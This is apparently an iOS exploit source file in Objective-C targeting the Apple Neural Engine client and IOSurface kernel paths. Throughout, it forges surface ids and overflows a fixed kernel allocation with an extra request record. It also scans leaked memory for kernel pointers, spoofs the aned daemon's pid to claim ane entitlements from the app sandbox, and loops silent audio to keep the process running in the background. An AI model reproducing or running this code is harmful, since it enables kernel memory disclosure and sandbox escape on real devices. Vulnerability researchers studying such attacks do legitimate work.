static int g_guestAudioTicks = 0;
static int64_t g_guestAudioSample0 = -1;
static double g_guestAudioRenderedS = 0;

/* v48.1 _ANEClient lane state (file scope so cleanup can always release) */
static id g_aneModelObj = nil;
static id g_aneClient = nil;
static id g_aneReq = nil;
static int g_aneModelOk = 0;
static int g_aneReqOk = 0;
/* v71 Direct B: in-bounds 128-record consumer on the same sharedConnection.
   CoreML B is cached (note 120) and never re-runs CheckandPrewire. First
   Direct evaluate of this model IS the concurrent consume. */
static id g_aneBModel = nil;
static id g_aneBReq = nil;
static id g_aneBClient = nil; /* v72: second _ANEClient if a selector returns a distinct object */
static int g_aneBOk = 0;
static int g_aneBReqOk = 0;
static uint32_t g_aneBOutSid = 0;
static int g_aneBFireRc = -1;
static double g_aneBFireT = NAN;
#define P044_GUEST_BLOOP_SEC 90.0

/* v68: the background-audio graph. playback+mixWithOthers, 1 s zero PCM buffer
   scheduled .loops on an AVAudioPlayerNode, engine.start. The IO callback
   is the assertion. A 2 s main-runloop health tick reclaims the session
   after an interruption; maxGap between ticks is the suspension oracle
   (a frozen process cannot fire the timer). Stopped at the OBSERVE tap. */
static void p044_guest_audio_recover(void);
static int p044_guest_audio_build(NSMutableString *out);

static void p044_guest_audio_note_render(void)
{
    AVAudioPlayerNode *p = g_guestAudioPlayer;
    AVAudioFormat *fmt = g_guestAudioFmt;
    if (!p || !fmt || fmt.sampleRate <= 0) return;
    AVAudioTime *t = p.lastRenderTime;
    if (!t || ![t isSampleTimeValid]) return;
    if (g_guestAudioSample0 < 0) g_guestAudioSample0 = t.sampleTime;
    double s = (double)(t.sampleTime - g_guestAudioSample0) / fmt.sampleRate;
    if (s > g_guestAudioRenderedS) g_guestAudioRenderedS = s;
}

static void p044_guest_audio_recover(void)
{
    if (!g_guestAudioWanted || !g_guestAudioEngine || !g_guestAudioPlayer) return;
    double now = [NSDate timeIntervalSinceReferenceDate];
    if (g_guestAudioTicks > 0 && g_guestAudioPrevTickT > 0) {
        double gap = now - g_guestAudioPrevTickT;
        if (gap > g_guestAudioMaxGap) g_guestAudioMaxGap = gap;
    }
    g_guestAudioTicks++;
    g_guestAudioPrevTickT = now;
    p044_guest_audio_note_render();
    if ([g_guestAudioEngine isRunning] && [g_guestAudioPlayer isPlaying]) return;
    NSError *err = nil;
    [[AVAudioSession sharedInstance] setActive:YES error:&err];
    if (![g_guestAudioEngine isRunning])
        [g_guestAudioEngine startAndReturnError:&err];
    if (![g_guestAudioPlayer isPlaying])
        [g_guestAudioPlayer play];
}

static void p044_guest_audio_install(void)
{
    NSNotificationCenter *nc = [NSNotificationCenter defaultCenter];
    if (!g_guestAudioObsInt) {
        g_guestAudioObsInt = [nc addObserverForName:AVAudioSessionInterruptionNotification
                                             object:nil
                                              queue:[NSOperationQueue mainQueue]
                                         usingBlock:^(NSNotification *note) {
            NSNumber *ty = note.userInfo[AVAudioSessionInterruptionTypeKey];
            if (ty && ty.unsignedIntegerValue == AVAudioSessionInterruptionTypeEnded)
                p044_guest_audio_recover();
        }];
    }
    if (!g_guestAudioObsReset) {
        g_guestAudioObsReset = [nc addObserverForName:AVAudioSessionMediaServicesWereResetNotification
                                               object:nil
                                                queue:[NSOperationQueue mainQueue]
                                           usingBlock:^(NSNotification *note) {
            (void)note;
            if (!g_guestAudioWanted) return;
            p044_guest_audio_build(nil);
        }];
    }
    if (g_guestAudioTimer) return;
    void (^arm)(void) = ^{
        if (g_guestAudioTimer || !g_guestAudioWanted) return;
        g_guestAudioTimer = [NSTimer timerWithTimeInterval:2.0 repeats:YES block:^(NSTimer *timer) {
            (void)timer;
            p044_guest_audio_recover();
        }];
        [[NSRunLoop mainRunLoop] addTimer:g_guestAudioTimer forMode:NSRunLoopCommonModes];
    };
    if ([NSThread isMainThread]) arm();
    else dispatch_async(dispatch_get_main_queue(), arm);
}

static int p044_guest_audio_build(NSMutableString *out)
{
    NSError *err = nil;
    AVAudioSession *sess = [AVAudioSession sharedInstance];
    [sess setCategory:AVAudioSessionCategoryPlayback
          withOptions:AVAudioSessionCategoryOptionMixWithOthers
                error:&err];
    if (err && out)
        [out appendFormat:@"  [v68] SESSION CATEGORY ERROR: %@\n", err.localizedDescription];
    err = nil;
    [sess setActive:YES error:&err];
    if (err && out)
        [out appendFormat:@"  [v68] SESSION ACTIVE ERROR: %@\n", err.localizedDescription];

    if (g_guestAudioPlayer) [g_guestAudioPlayer stop];
    if (g_guestAudioEngine) [g_guestAudioEngine stop];
    g_guestAudioEngine = [[AVAudioEngine alloc] init];
    g_guestAudioPlayer = [[AVAudioPlayerNode alloc] init];
    [g_guestAudioEngine attachNode:g_guestAudioPlayer];
    g_guestAudioFmt = [g_guestAudioEngine.mainMixerNode outputFormatForBus:0];
    if (!g_guestAudioFmt || g_guestAudioFmt.sampleRate < 8000.0 || g_guestAudioFmt.channelCount < 1)
        g_guestAudioFmt = [[AVAudioFormat alloc] initStandardFormatWithSampleRate:44100 channels:2];
    [g_guestAudioEngine connect:g_guestAudioPlayer to:g_guestAudioEngine.mainMixerNode format:g_guestAudioFmt];
    AVAudioFrameCount frames = (AVAudioFrameCount)g_guestAudioFmt.sampleRate;
    if (frames < 1) frames = 44100;
    g_guestAudioBuf = [[AVAudioPCMBuffer alloc] initWithPCMFormat:g_guestAudioFmt frameCapacity:frames];
    if (!g_guestAudioBuf) {
        if (out) [out appendString:@"  [v68] AUDIO ENGINE FAILED: silence buffer\n"];
        return 0;
    }
    g_guestAudioBuf.frameLength = frames; /* zero-filled; gain stays 1. Silence is the samples. */
    [g_guestAudioPlayer scheduleBuffer:g_guestAudioBuf
                               atTime:nil
                              options:AVAudioPlayerNodeBufferLoops
                   completionHandler:nil];
    err = nil;
    if (![g_guestAudioEngine startAndReturnError:&err]) {
        if (out) [out appendFormat:@"  [v68] AUDIO ENGINE START FAILED: %@\n",
            err ? err.localizedDescription : (NSString *)@"start failed"];
        return 0;
    }
    [g_guestAudioPlayer play];
    g_guestAudioSample0 = -1;
    return [g_guestAudioEngine isRunning];
}

static void p044_guest_audio_start(NSMutableString *out)
{
    if (g_guestAudioWanted && g_guestAudioEngine && [g_guestAudioEngine isRunning] &&
        g_guestAudioPlayer && [g_guestAudioPlayer isPlaying]) {
        double wall = (g_guestAudioStartT > 0)
            ? ([NSDate timeIntervalSinceReferenceDate] - g_guestAudioStartT) : 0;
        [out appendFormat:@"  [v68] AUDIO ENGINE STILL RUNNING (wall=%.0fs ticks=%d maxGap=%.1fs rendered=%.1fs) — background now; OBSERVE logs maxGap\n",
            wall, g_guestAudioTicks, g_guestAudioMaxGap, g_guestAudioRenderedS];
        return;
    }
    g_guestAudioWanted = 1;
    if (g_guestAudioStartT == 0)
        g_guestAudioStartT = [NSDate timeIntervalSinceReferenceDate];
    if (!p044_guest_audio_build(out)) {
        [out appendString:@"  [v68] AUDIO PLAY FAILED (process may suspend when backgrounded)\n"];
        return;
    }
    p044_guest_audio_install();
    [out appendString:@"  [v68] AUDIO ENGINE ON (AVAudioEngine looping silence, mixWithOthers, 2s health) — the IO callback keeps this process unsuspended once backgrounded\n"];
}

static void p044_guest_audio_stop(NSMutableString *out)
{
    if (!g_guestAudioWanted && !g_guestAudioEngine) return;
    p044_guest_audio_note_render();
    double now = [NSDate timeIntervalSinceReferenceDate];
    double wall = (g_guestAudioStartT > 0) ? (now - g_guestAudioStartT) : 0;
    /* Fold the gap from the last tick into this tap. Opening the app to
       observe can fire one resume tick first; maxGap already captured that
       stall inside recover(). If the tick has not fired yet, this measures it. */
    if (g_guestAudioTicks > 0 && g_guestAudioPrevTickT > 0) {
        double gap = now - g_guestAudioPrevTickT;
        if (gap > g_guestAudioMaxGap) g_guestAudioMaxGap = gap;
    }
    int engineOn = (g_guestAudioEngine && [g_guestAudioEngine isRunning]) ? 1 : 0;
    int playing = (g_guestAudioPlayer && [g_guestAudioPlayer isPlaying]) ? 1 : 0;
    /* Timer period is 2 s. maxGap stays under a few seconds only if the
       process was scheduled for the whole window. */
    BOOL ran = (wall > 5.0 && g_guestAudioTicks >= 3 &&
                g_guestAudioMaxGap > 0 && g_guestAudioMaxGap < 8.0);
    [out appendFormat:@"  [v68] AUDIO TELEMETRY: engine=%d playing=%d ticks=%d maxGap=%.1fs rendered=%.1fs wall=%.1fs — %@\n",
        engineOn, playing, g_guestAudioTicks, g_guestAudioMaxGap, g_guestAudioRenderedS, wall,
        ran ? @"health timer ran the WHOLE window — process was UNSUSPENDED backgrounded"
            : @"health timer FROZE — process was suspended (audio assertion did not hold)"];
    g_guestAudioWanted = 0;
    if (g_guestAudioTimer) {
        [g_guestAudioTimer invalidate];
        g_guestAudioTimer = nil;
    }
    NSNotificationCenter *nc = [NSNotificationCenter defaultCenter];
    if (g_guestAudioObsInt) {
        [nc removeObserver:g_guestAudioObsInt];
        g_guestAudioObsInt = nil;
    }
    if (g_guestAudioObsReset) {
        [nc removeObserver:g_guestAudioObsReset];
        g_guestAudioObsReset = nil;
    }
    if (g_guestAudioPlayer) [g_guestAudioPlayer stop];
    if (g_guestAudioEngine) [g_guestAudioEngine stop];
    g_guestAudioPlayer = nil;
    g_guestAudioEngine = nil;
    g_guestAudioBuf = nil;
    g_guestAudioFmt = nil;
    g_guestAudioStartT = 0;
    g_guestAudioPrevTickT = 0;
    g_guestAudioMaxGap = 0;
    g_guestAudioTicks = 0;
    g_guestAudioSample0 = -1;
    g_guestAudioRenderedS = 0;
    NSError *err = nil;
    [[AVAudioSession sharedInstance] setActive:NO
                                   withOptions:AVAudioSessionSetActiveOptionNotifyOthersOnDeactivation
                                         error:&err];
    [out appendString:@"  [v68] BACKGROUND AUDIO OFF (process may suspend again)\n"];
}

static void cls_reset(void) {
    g_cls_fp = g_cls_kptr = g_cls_kptr_tail = 0;
    g_cls_body_forged = g_cls_desc_forged = g_cls_reject = g_cls_desc_reject = 0;
    g_cls_forge_sid = 0;
    g_cls_out_entry = 0;
    g_cls_readback = 0;
    g_aneBOk = g_aneBReqOk = 0;
    g_aneBOutSid = 0;
    g_aneBFireRc = -1;
    g_aneBFireT = NAN;
    g_aneBClient = nil;
    g_forgeCount = 0;
    g_yB1 = g_yB2 = NAN;
    g_foreignOutSid = 0; g_foreignUsePre = g_foreignUsePost = 0;
    g_foreignSnapValid = 0; g_foreignDiff = 0; g_foreignLockRc = -1;
    memset(g_foreignSnap, 0, sizeof(g_foreignSnap));
    g_expectedSum = NAN;
    p044TargetSidOverride = 0;
    p044FillTileValid = 0; p044FillTile = 0;
    p044FillPatternCount = 0; memset(p044FillPattern, 0, sizeof(p044FillPattern));
}

static void kptr_scan(uint8_t *buf, uint32_t victim, NSMutableString *out) {
    for (size_t j = 0; j + 8 <= PAYLOAD_SIZE; j += 4) {
        uint64_t val = *(uint64_t *)&buf[j];
        if ((uint32_t)(val >> 32) == 0xfffffff0u) {
            g_cls_kptr++;
            if (j >= 0x3e0) g_cls_kptr_tail++;
            [out appendFormat:@"    *** KPTR victim=%u body[0x%zx] = 0x%016llx ***\n",
                victim, j, (unsigned long long)val];
        }
    }
}

/* v27 D3: fingerprint_scan. Scans 16B-stride fingerprint surface
   [u32 surfaceId][u32 0xcN counter][1][1] from `start` (rounded down to a
   4-byte boundary) to end. C2: uses `start` so port-kind callers can skip the
   descriptor region. v47 E5: surface u32 membership in the forge set =>
   FORGED-SID (client-chosen sid in the spilled record body). */
static void fingerprint_scan(uint8_t *buf, size_t start, NSMutableString *out) {
    for (size_t j = (start & ~(size_t)3); j + 16 <= PAYLOAD_SIZE; j += 4) {
        uint32_t surfaceVal = *(uint32_t *)&buf[j];
        uint32_t counter = *(uint32_t *)&buf[j + 4];
        if (counter >= 0xc0u && counter <= 0xffu &&
            *(uint32_t *)&buf[j + 8] == 1u &&
            *(uint32_t *)&buf[j + 12] == 1u) {
            int forged = 0;
            for (uint32_t k = 0; k < g_forgeCount; k++) {
                if (g_forgeSids[k] == surfaceVal) { forged = 1; break; }
            }
            if (forged) {
                g_cls_forge_sid++;
                [out appendFormat:@"    *** FORGED-SID @0x%zx surface=%u counter=0x%x (client-chosen sid in spilled record) ***\n",
                    j, surfaceVal, counter];
            } else {
            g_cls_fp++;
                [out appendFormat:@"    *** FINGERPRINT @0x%zx surface=%u [u32 0x%x counter][1][1] ***\n",
                    j, surfaceVal, counter];
            }
        }
    }
}

/* v51: A's OUTPUT entry. RAW DUMP CONFIRMED (v50 run 1 @body+0x444, run 2
   same): the type-2 second loop writes the output record as
   {outSid, 0x00000000, 1, 2} — symbolIndex field is 0, NOT 0xfe, and the
   flags word is {1,2}. v50's scan pattern {outSid, 0xfe} was blind to it.
   Primary pattern now {outSid, 0}; keep {outSid, 0xfe} as a legacy probe. */
static void out_entry_scan(uint8_t *buf, NSMutableString *out) {
    if (!g_p044_outSid) return;
    for (size_t j = 0; j + 16 <= PAYLOAD_SIZE; j += 4) {
        if (*(uint32_t *)&buf[j] != g_p044_outSid) continue;
        uint32_t sym = *(uint32_t *)&buf[j + 4];
        uint32_t f0 = *(uint32_t *)&buf[j + 8], f1 = *(uint32_t *)&buf[j + 12];
        if (sym == 0x0u && f0 == 1u && f1 == 2u) {
            g_cls_out_entry++;
            [out appendFormat:
                @"    *** OUT-ENTRY @0x%zx sid=%u sym=0 flags={1,2} "
                @"(EXACT v50 raw-dump shape {outSid,0,1,2}) ***\n", j, g_p044_outSid];
        } else if (sym == 0xfeu) {
            g_cls_out_entry++;
            [out appendFormat:
                @"    *** OUT-ENTRY @0x%zx sid=%u sym=0xfe flags=%08x %08x "
                @"(legacy 0xfe shape) ***\n", j, g_p044_outSid, f0, f1];
        }
    }
}

#pragma mark - IOSurface stage pool (v47 E2, p082 dlsym shape — no surface headers)

typedef CFTypeRef (*p044_sf_create_t)(CFDictionaryRef props);
typedef uint32_t (*p044_sf_getid_t)(CFTypeRef surf);
typedef void *(*p044_sf_base_t)(CFTypeRef surf);
typedef size_t (*p044_sf_allocsz_t)(CFTypeRef surf);
typedef int (*p044_sf_lock_t)(CFTypeRef surf, uint32_t opts, uint32_t *seed);
typedef CFTypeRef (*p044_sf_lookup_t)(uint32_t sid); /* v51: by GLOBAL id */
typedef uint32_t (*p044_sf_usecount_t)(CFTypeRef surf); /* v52 */

static p044_sf_create_t p044_sfCreate;
static p044_sf_getid_t p044_sfGetID;
static p044_sf_base_t p044_sfBase;
static p044_sf_allocsz_t p044_sfAllocSz;
static p044_sf_lock_t p044_sfLock;
static p044_sf_lock_t p044_sfUnlock;
static p044_sf_lookup_t p044_sfLookup; /* v51 */
static p044_sf_usecount_t p044_sfUseCount; /* v52 */
/* v78 ATTRIBUTION. Birth census: taken in the app's init(), before any probe
   runs. A sid that already resolved there existed before this process did
   anything, so it is not a surface this process created. Device lesson
   (20:33 -> 20:35): sid 117 was a 15 MB in-use surface in p152 and a 16 KB
   zeroed one two minutes later in p044 — ids are recycled, so an id from an
   earlier tap proves nothing. */
typedef uint32_t (*p044_sf_u32_t)(CFTypeRef surf);
enum { P044_SID_MAX = 1200 };
typedef struct { uint32_t size, fmt, w, h, bpr; uint8_t live; } p044_sid_desc;
static p044_sid_desc g_birth[P044_SID_MAX + 1];
static int g_birthDone = 0;
static int g_targetKind = 0;   /* v78: 1 = guest-proven, 2 = foreign gate passed */
static void p044_sf_resolve_v78(void);            /* defined with the other v78 helpers */
static int  p044_target_gate(uint32_t sid, CFTypeRef f, NSString **why);

static int p044_surface_syms(NSMutableString *out) {
    if (p044_sfCreate && p044_sfGetID) return 1;
    p044_sfCreate  = (p044_sf_create_t)dlsym(RTLD_DEFAULT, "IOSurfaceCreate");
    p044_sfGetID   = (p044_sf_getid_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    p044_sfBase    = (p044_sf_base_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetBaseAddress");
    p044_sfAllocSz = (p044_sf_allocsz_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetAllocSize");
    p044_sfLock    = (p044_sf_lock_t)dlsym(RTLD_DEFAULT, "IOSurfaceLock");
    p044_sfUnlock  = (p044_sf_lock_t)dlsym(RTLD_DEFAULT, "IOSurfaceUnlock");
    p044_sfLookup  = (p044_sf_lookup_t)dlsym(RTLD_DEFAULT, "IOSurfaceLookup"); /* v51 */
    p044_sfUseCount = (p044_sf_usecount_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetUseCount"); /* v52 */
    p044_sf_resolve_v78(); /* width / height / row / format (NULL-tolerant) */
    [out appendFormat:@"  IOSurface dlsym: create=%d getid=%d base=%d allocsz=%d lock=%d unlock=%d lookup=%d usecount=%d\n",
        p044_sfCreate != NULL, p044_sfGetID != NULL, p044_sfBase != NULL,
        p044_sfAllocSz != NULL, p044_sfLock != NULL, p044_sfUnlock != NULL,
        p044_sfLookup != NULL, p044_sfUseCount != NULL];
    return (p044_sfCreate && p044_sfGetID && p044_sfBase &&
            p044_sfAllocSz && p044_sfLock && p044_sfUnlock) ? 1 : 0;
}

static CFTypeRef p044_surface_create(size_t allocSize, NSMutableString *out) {
    if (!p044_sfCreate) return NULL;
    int w = 16, h = 16;
    size_t bpr = 64;
    CFNumberRef cw = CFNumberCreate(kCFAllocatorDefault, kCFNumberIntType, &w);
    CFNumberRef ch = CFNumberCreate(kCFAllocatorDefault, kCFNumberIntType, &h);
    CFNumberRef cbpr = CFNumberCreate(kCFAllocatorDefault, kCFNumberCFIndexType, &bpr);
    CFNumberRef cas = CFNumberCreate(kCFAllocatorDefault, kCFNumberCFIndexType, &allocSize);
    const void *keys[] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
                           CFSTR("IOSurfaceBytesPerRow"), CFSTR("IOSurfaceAllocSize") };
    const void *vals[] = { cw, ch, cbpr, cas };
    CFDictionaryRef props = CFDictionaryCreate(kCFAllocatorDefault, keys, vals, 4,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    CFTypeRef surf = p044_sfCreate(props);
    P044_RELEASE(props);
    P044_RELEASE(cw); P044_RELEASE(ch); P044_RELEASE(cbpr); P044_RELEASE(cas);
    if (!surf) {
        [out appendString:@"  surface create failed\n"];
        return NULL;
    }
    return surf;
}

static void p044_surface_fill_u32(CFTypeRef surf, uint32_t word) {
    if (!surf || !p044_sfBase || !p044_sfAllocSz || !p044_sfLock || !p044_sfUnlock) return;
    if (p044_sfLock(surf, 0, NULL) != 0) return;
    uint32_t *base = (uint32_t *)p044_sfBase(surf);
    size_t n = p044_sfAllocSz(surf) / sizeof(uint32_t);
    if (base && n) {
        for (size_t i = 0; i < n; i++) base[i] = word;
    }
    p044_sfUnlock(surf, 0, NULL);
}

/* Stage N_SURF surfaces in OUR registry (all 16KB, ZERO-filled) except the
   LAST one, which carries SURF_MARK and becomes sid_C — the forge head.
   Every created sid is collected into sidsOut for the forge set. */
static void p044_stage_surfaces(uint32_t *sidsOut, uint32_t maxOut,
                                uint32_t *sidCOut, uint32_t *firstSidOut,
                                NSMutableString *out) {
    *sidCOut = 0;
    *firstSidOut = 0;
    g_nSurf = 0;
    for (uint32_t i = 0; i < N_SURF; i++) {
        CFTypeRef s = p044_surface_create(0x4000, out);
        if (!s) break;
        uint32_t sid = p044_sfGetID(s);
        p044_surface_fill_u32(s, (i == N_SURF - 1) ? SURF_MARK : SURF_ZERO);
        if (g_nSurf < 512u) {
            g_surfs[g_nSurf++] = s;
            g_surfSids[g_nSurf - 1] = p044_sfGetID ? p044_sfGetID(s) : 0;   /* the sid-table fill */
            if (sidsOut && i < maxOut) sidsOut[i] = sid;
            if (g_nSurf == 1) *firstSidOut = sid;
            *sidCOut = sid; /* last successful create wins */
        } else {
            P044_RELEASE(s);
        }
    }
    [out appendFormat:@"  [+] staged %u IOSurfaces 16KB (ZERO-filled; last sid=%u MARK=0x%x)\n",
        g_nSurf, *sidCOut, SURF_MARK];
}

#pragma mark - v48.1 _ANEClient request lane (run#1: raw conn CLOSED — handle binds to sharedConnection)

/* Shevchenko PoC transport (39_NEW_POC_CROSSREF test()): the model is loaded
   AND evaluated on the SAME _ANEClient sharedConnection, and the request
   carries OUR IOSurface objects — ids[] are our sids at request-build time.
   No raw IOConnect send: the program handle binds to the loading connection
   (run#1: fresh conn -> sel0 kr=0x5, sel2 0xe00002c2). */

#define P044_REQ_IN 192u
/* v58/v70/v73 REQ_IN is INPUT count. Table records = N + 1 output.
   N=191 → 192 records = in-bounds (B1). N=192 → 193 records = 1-record OOB
   at neighbor+0 (note 149 candidate 2 / note 175). Default is 192 so a
   sideload without HouseArrest still fires 1-record OOB. Documents/p044_req_in.txt
   overrides N for one tap (consumed). Write 191 for in-bounds. Do not treat N
   as the table count. Do not remaining-fire 254. */
static uint32_t p044ReqInOverride;
static uint32_t p044_req_in(void) { return p044ReqInOverride ? p044ReqInOverride : P044_REQ_IN; }
/* v75 Stage-B probe (note 226): Documents/p044_proc_idx.txt = decimal value for
   the request's procedureIndex argument. The Ghidra decode of the ANE
   program-setup path (FUN_8739b14) performs the entitlement checks
   (com.apple.ane.memoryUnwiring* / increased-model-size-limit) against a task
   found BY A REQUEST-SUPPLIED PID — if the ride-through reaches that pid
   field, setting this to com.apple.aned's pid (found via kern.proc) claims
   the ane.* gates from the app sandbox. procIdx=0 = stock. Consumed on read. */
static uint32_t p044ProcIdxOverride;
/* v75e cache-jitter counter: one fresh cache identity per load attempt */
static uint32_t s_p044CacheJitter;
static uint32_t p044_proc_idx(void) { return p044ProcIdxOverride ? p044ProcIdxOverride : 0; }
/* v75c loadModel door (note 249 / weightBufs): Documents/p044_load_model.txt
   present = route the load through the DAEMON path — _ANEClient
   loadDataModel/loadModel:options:qos:error: (XPC to aned, kernel-side pid =
   aned's own, entitled) instead of doLoadModel. weightBufs' vehicle never
   touches the evaluate path; if the Stage-B record machinery rides aned's
   load, the procIdx wall (proven note 249) is out of the path. Consumed. */
static int p044UseDaemonLoad;
static int p044_daemon_load(void) { return p044UseDaemonLoad; }
/* v56: 602112 -> 0x4000. Note 127 proved CheckandPrewire marshals into a FIXED
   kalloc.3072 object (192-record capacity) regardless of request count — the
   overflow is the mechanism, not the geometry. The remaining variable is why
   ANE_MemoryMapRequest_gated returns 0xe00002c2 (kIOReturnBadArgument, note
   126 §2): if small surfaces pass or fail with a DIFFERENT code, size
   validation is the arg check; identical 0x2c2 keeps the count itself suspect.
   CoreML's fallback fire keeps its own 602112 geometry either way. */
#define P044_REQ_IN_BYTES 0x4000u
#define P044_REQ_OUT_BYTES 0x4000u

/* PoC input-surface geometry: w=size/4, h=1, bpr=size, bpe=4, fill byte. */
static CFTypeRef p044_surface_create_poc(size_t size, uint8_t fill) {
    if (!p044_sfCreate || !p044_sfBase || !p044_sfAllocSz || !p044_sfLock || !p044_sfUnlock) return NULL;
    int w = (int)(size / 4);
    int h = 1;
    size_t bpr = size;
    int bpe = 4;
    CFNumberRef cw = CFNumberCreate(kCFAllocatorDefault, kCFNumberIntType, &w);
    CFNumberRef ch = CFNumberCreate(kCFAllocatorDefault, kCFNumberIntType, &h);
    CFNumberRef cbpr = CFNumberCreate(kCFAllocatorDefault, kCFNumberCFIndexType, &bpr);
    CFNumberRef cbpe = CFNumberCreate(kCFAllocatorDefault, kCFNumberIntType, &bpe);
    CFNumberRef cas = CFNumberCreate(kCFAllocatorDefault, kCFNumberCFIndexType, &size);
    const void *keys[] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
                           CFSTR("IOSurfaceBytesPerRow"), CFSTR("IOSurfaceBytesPerElement"),
                           CFSTR("IOSurfaceAllocSize") };
    const void *vals[] = { cw, ch, cbpr, cbpe, cas };
    CFDictionaryRef props = CFDictionaryCreate(kCFAllocatorDefault, keys, vals, 5,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    CFTypeRef surf = p044_sfCreate(props);
    P044_RELEASE(props);
    P044_RELEASE(cw); P044_RELEASE(ch); P044_RELEASE(cbpr); P044_RELEASE(cbpe); P044_RELEASE(cas);
    if (!surf) return NULL;
    if (p044_sfLock(surf, 0, NULL) == 0) {
        uint8_t *base = (uint8_t *)p044_sfBase(surf);
        size_t n = p044_sfAllocSz(surf);
        if (base && n) memset(base, fill, n);
        p044_sfUnlock(surf, 0, NULL);
    }
    return surf;
}

/* v56 attempt helper: one _ANEModel create + compile + load + handle read.
   Sets g_aneModelObj/g_aneClient/g_aneModelOk and logs the programHandle. */
static int p044_ane_load_attempt(Class Model, Class Client, NSURL *url,
                                 NSDictionary *opts, NSString *key, id cacheID,
                                 NSMutableString *out) {
    /* v75e cache-jitter: the 13:46 fire decoded the "Program Inference
       error" as INPUT-COUNT MISMATCH (kernel InitialChecks gate: "inputs
       passed (192) does not match expected (254) for procedure net") —
       cacheURLIdentifier reuse returned the STALE 254-in compiled program
       from the ModelAssetsCache. Per-tap unique cache id = fresh compile,
       fresh procedure, shape-matched expectations. */
    id jitCacheID = cacheID;
    if (jitCacheID) {
        jitCacheID = [NSString stringWithFormat:@"%@-%u@%u",
            (NSString *)jitCacheID, (unsigned)getpid(), ++s_p044CacheJitter];
    }
    id model = ((id (*)(id, SEL, id, id, id, id))objc_msgSend)(
        Model, NSSelectorFromString(@"modelAtURLWithSourceURL:sourceURL:key:cacheURLIdentifier:"),
        url, url, key, jitCacheID);
    if (!model) {
        [out appendString:@"  _ANEModel create returned nil\n"];
        return 0;
    }
    id client = ((id (*)(id, SEL))objc_msgSend)(Client, NSSelectorFromString(@"sharedConnection"));
    NSError *err = nil;
    /* qos CLOSED (v54): qos 2 on compile+load produced the identical
       status=0x2 statusType=0x9. qos stays 2 (PoC parity). */
    SEL compileSel = NSSelectorFromString(@"compileModel:options:qos:error:");
    /* v75c: daemon door (weightBufs vehicle, note 249) or the direct doLoadModel. */
    SEL loadSel = NSSelectorFromString(p044_daemon_load()
        ? @"loadModel:options:qos:error:"
        : @"doLoadModel:options:qos:error:");
    if ([client respondsToSelector:compileSel]) {
        ((BOOL (*)(id, SEL, id, id, unsigned, NSError **))objc_msgSend)(
            client, compileSel, model, opts, 2, &err);
    }
    if ([client respondsToSelector:loadSel]) {
        ((BOOL (*)(id, SEL, id, id, unsigned, NSError **))objc_msgSend)(
            client, loadSel, model, opts, 2, &err);
    }
    uint64_t h = 0;
    SEL phSel = NSSelectorFromString(@"programHandle");
    if ([model respondsToSelector:phSel]) {
        h = ((unsigned long long (*)(id, SEL))objc_msgSend)(model, phSel);
    }
    /* PoC logs getCacheURLIdentifier after load (line ~241) */
    id cache = nil;
    SEL cacheSel = NSSelectorFromString(@"getCacheURLIdentifier");
    if ([model respondsToSelector:cacheSel]) {
        cache = ((id (*)(id, SEL))objc_msgSend)(model, cacheSel);
    }
    [out appendFormat:@"  ANE programHandle=0x%llx err=%@ cache=%@ (%s)\n",
        (unsigned long long)h, err.localizedDescription ?: @"ok",
        cache ?: @"<nil>",
        h != 0 ? "evaluate armed on sharedConnection" : "handle=0 — evaluate NOT armed"];
    g_aneModelObj = model;
    g_aneClient = client;
    g_aneModelOk = (h != 0);
    return g_aneModelOk;
}

/* _ANEModel + _ANEClient sharedConnection load. Handle MUST come back
   non-zero for the evaluate to be armed (PoC aborts on zero handle).
   v56 LANE FIX (notes 126/127): MIL compile is dead on-device for this
   geometry (ANECCompile FAILED, ZinCompilerCoreClassic.cpp:302), but the
   direct lane (client-chosen sids) needs a non-zero handle. If the primary
   transport yields handle==0, retry once with the mlmodelc URL + v54
   transport (opts @{}, key p044, cacheID p044) so the lane arms anyway. */
static int p044_ane_load_model(NSURL *url, NSURL *fallbackURL, NSMutableString *out) {
    dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine",
           RTLD_NOW | RTLD_GLOBAL);
    Class Model = NSClassFromString(@"_ANEModel");
    Class Client = NSClassFromString(@"_ANEClient");
    if (!Model || !Client || !url) {
        [out appendFormat:@"  _ANEModel/client/url missing url=%@ cls=%d/%d\n",
            url.lastPathComponent ?: @"<nil>", Model != Nil, Client != Nil];
        return 0;
    }
    @try {
        /* v56: PoC MIL transport (ViewController.m load_model, lines 226-249).
           v54 closed qos; v55a closed the bundle wiring. Remaining deltas vs
           the known-good transport: model TYPE (MIL bundle vs .mlmodelc) and
           key/cacheID — handled by the lane-fix retry below. */
        NSFileManager *fm = [NSFileManager defaultManager];
        NSString *mil = [url.path stringByAppendingPathComponent:@"model.mil"];
        BOOL urlIsDir = NO;
        BOOL milOk = url.path != nil
                     && [fm fileExistsAtPath:url.path isDirectory:&urlIsDir] && urlIsDir
                     && [fm fileExistsAtPath:mil];
        NSDictionary *opts;
        NSString *key;
        id cacheID;
        if (milOk) {
            opts = @{
                @"kANEFModelCacheIdentifierUsingSourceURLKey": @YES,
                @"kANEFCompilationInitiatedByE5MLKey": @YES,
                @"kANEFCompilerOptionsFilenameKey": @"options.plist",
                @"kANEFModelType": @"kANEFModelMIL",
                @"kANEFNetPlistFilenameKey": @"model.mil",
            };
            key = @"XVRC27/mach_msg_min/model.anehash";
            cacheID = nil;
            [out appendString:@"  [v56] MIL transport: PoC key + opts dict + model/ dir\n"];
        } else {
            opts = @{};
            key = @"p044";
            cacheID = @"p044";
            [out appendString:@"  [v56] MIL dir missing — mlmodelc transport (v54)\n"];
        }
        int ok = p044_ane_load_attempt(Model, Client, url, opts, key, cacheID, out);
        if (!ok && fallbackURL && ![fallbackURL isEqual:url]) {
            [out appendString:@"  [v56] LANE FIX: handle=0 — retrying mlmodelc URL + v54 transport "
                              @"(opts @{}, key p044) so the direct lane arms\n"];
            ok = p044_ane_load_attempt(Model, Client, fallbackURL, @{}, @"p044", @"p044", out);
        }
        return ok;
    } @catch (NSException *ex) {
        [out appendFormat:@"  _ANEModel exception %@\n", ex.reason ?: @"?"];
        return 0;
    }
